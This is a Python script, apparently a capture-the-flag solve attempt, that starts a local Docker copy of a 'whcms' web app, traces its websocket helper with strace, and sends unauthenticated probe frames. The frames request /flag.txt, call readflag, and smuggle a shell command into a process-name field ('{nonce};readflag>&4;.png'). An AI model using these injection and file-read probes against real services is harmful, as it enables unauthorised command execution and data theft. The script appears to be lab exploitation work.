#!/usr/bin/env python3
from __future__ import annotations

import base64
import contextlib
import hashlib
import json
import os
import shutil
import socket
import sqlite3
import subprocess
import time
from pathlib import Path


CHAL = Path(__file__).resolve().parents[2]
ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "unauth_ws_syscall_trace"
RUNTIME = OUT / "runtime"
SOCK = OUT / "sock" / "whws.sock"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
INNER = CHAL / "solve" / "attempt-codex-03" / "whws_inner" / "whws_inner.elf"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
NAME = "whcms-codex09-ws-syscall"


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return env


def run(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, cwd=CHAL, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=docker_env(), timeout=timeout)


def rel(path: Path) -> str:
    return str(path.relative_to(CHAL))


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def prepare() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    SOCK.parent.mkdir(parents=True, exist_ok=True)
    for source_rel in [
        "data/whcms.sqlite",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / source_rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / source_rel, dst)
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        db.execute(
            "insert into posts(title, body, author, public, created_at) values(?,?,?,?,datetime('now'))",
            ("ws-syscall-control", "ws-syscall-body", "codex09", 1),
        )
        db.commit()
    finally:
        db.close()


def start_stack(port: int) -> subprocess.Popen:
    run(["docker", "rm", "-f", NAME], timeout=15)
    script = f"""
set -euo pipefail
apt-get update >/tmp/apt.log 2>&1
apt-get install -y --no-install-recommends strace >/tmp/apt2.log 2>&1
cp /work/{INNER.relative_to(CHAL)} /tmp/whws_inner
chmod 755 /tmp/whws_inner
rm -f /work/{SOCK.relative_to(CHAL)}
printf '%s\\n' 'NHNC{{WS_SYSCALL_LOCAL_FLAG}}' >/flag.txt
chown root:root /flag.txt
chmod 0400 /flag.txt
export APP_ROOT=/app
export DATA_DIR=/app/data
export CONFIG_DIR=/app/config
export LOG_DIR=/app/logs
export UPLOAD_DIR=/app/uploads
export DB_PATH=/app/data/whcms.sqlite
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export SIGNER_URL=http://127.0.0.1:9100
export HTTP_PORT=3000
export SIGNER_PORT=9100
export WS_SOCKET_PATH=/work/{SOCK.relative_to(CHAL)}
mkdir -p /app/data /app/config /app/logs /app/uploads /run/whcms
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms
gosu whcms /app/bin/whcms-signer >/work/{rel(OUT / 'signer.stdout')} 2>/work/{rel(OUT / 'signer.stderr')} &
strace -ff -s 240 -e trace=file,process,network -o /work/{rel(OUT / 'strace_whws')} gosu whcms /tmp/whws_inner >/work/{rel(OUT / 'whws.stdout')} 2>/work/{rel(OUT / 'whws.stderr')} &
gosu whcms /app/bin/whcms-web >/work/{rel(OUT / 'web.stdout')} 2>/work/{rel(OUT / 'web.stderr')} &
wait
"""
    cmd = [
        "docker",
        "run",
        "--rm",
        "--name",
        NAME,
        "-p",
        f"127.0.0.1:{port}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--platform",
        "linux/amd64",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        script,
    ]
    return subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"), env=docker_env())


def wait_ready(proc: subprocess.Popen, port: int) -> None:
    deadline = time.time() + 100
    http_ok = False
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"container exited early rc={proc.returncode}")
        if not http_ok:
            try:
                with socket.create_connection(("127.0.0.1", port), timeout=1.0) as sock:
                    sock.sendall(b"GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
                    if b"200 OK" in sock.recv(4096):
                        http_ok = True
            except OSError:
                pass
        if http_ok and SOCK.exists():
            time.sleep(0.5)
            return
        time.sleep(0.25)
    raise RuntimeError("stack not ready")


def ws_key(label: str) -> str:
    return base64.b64encode(hashlib.sha1(label.encode()).digest()[:16]).decode()


def frame_text(msg: str, mask: bytes = b"K9z2") -> bytes:
    data = msg.encode()
    if len(data) < 126:
        hdr = bytes([0x81, 0x80 | len(data)])
    else:
        hdr = bytes([0x81, 0x80 | 126]) + len(data).to_bytes(2, "big")
    return hdr + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(data))


def recv_idle(sock: socket.socket, idle: float = 0.25, total: float = 1.5) -> bytes:
    sock.setblocking(False)
    end = time.time() + total
    quiet = time.time() + idle
    out = []
    while time.time() < end and time.time() < quiet:
        try:
            chunk = sock.recv(4096)
            if not chunk:
                break
            out.append(chunk)
            quiet = time.time() + idle
        except BlockingIOError:
            time.sleep(0.03)
    sock.setblocking(True)
    return b"".join(out)


def send_ws_frames(port: int, frames: list[dict]) -> dict:
    req = (
        f"GET /ws HTTP/1.1\r\n"
        f"Host: 127.0.0.1:{port}\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        f"Sec-WebSocket-Key: {ws_key(str(time.time()))}\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n"
    ).encode()
    raw = b""
    with socket.create_connection(("127.0.0.1", port), timeout=4.0) as sock:
        sock.sendall(req)
        raw += recv_idle(sock, 0.4, 1.0)
        for frame in frames:
            sock.sendall(frame_text(json.dumps(frame, separators=(",", ":"))))
            raw += recv_idle(sock, 0.3, 1.0)
    return {"raw_hex": raw.hex(), "raw_text": raw.decode("utf-8", "replace")}


def collect_strace() -> list[dict]:
    rows = []
    needles = ["/flag", "readflag", "execve", "clone", "fork", "vfork", "ffmpeg", "/app/uploads", "openat", "connect", "accept", "bind", "listen"]
    for path in sorted(OUT.glob("strace_whws*")):
        text = path.read_text(errors="replace")
        interesting = [line for line in text.splitlines() if any(n in line for n in needles)]
        rows.append({"file": path.name, "interesting": interesting[:500]})
    return rows


def main() -> int:
    prepare()
    port = free_port()
    proc = start_stack(port)
    nonce = f"codex09sys{int(time.time())}"
    try:
        wait_ready(proc, port)
        frames = [
            {"type": "message", "text": nonce},
            {"type": "process", "name": nonce},
            {"type": "debug", "path": "/flag.txt"},
            {"type": "file", "path": "/flag.txt"},
            {"type": "read", "path": "/flag.txt"},
            {"type": "readflag", "nonce": nonce},
            {"type": "auth", "token": ""},
            {"type": "process", "name": f"{nonce};readflag>&4;.png"},
        ]
        ws_result = send_ws_frames(port, frames)
        time.sleep(0.5)
        strace = collect_strace()
        blob = json.dumps(strace) + ws_result["raw_text"]
        summary = {
            "nonce": nonce,
            "port": port,
            "ws_result": ws_result,
            "strace": strace,
            "flag_marker_seen": "NHNC{" in blob or "WS_SYSCALL_LOCAL_FLAG" in blob,
            "readflag_seen": "readflag" in blob,
            "flag_path_seen": "/flag" in blob,
            "exec_seen": "execve" in blob or "ffmpeg" in blob,
        }
        (OUT / "report.json").write_text(json.dumps(summary, indent=2) + "\n")
        (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
        print(json.dumps(summary, indent=2))
    finally:
        run(["docker", "rm", "-f", NAME], timeout=20)
        try:
            proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            proc.kill()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
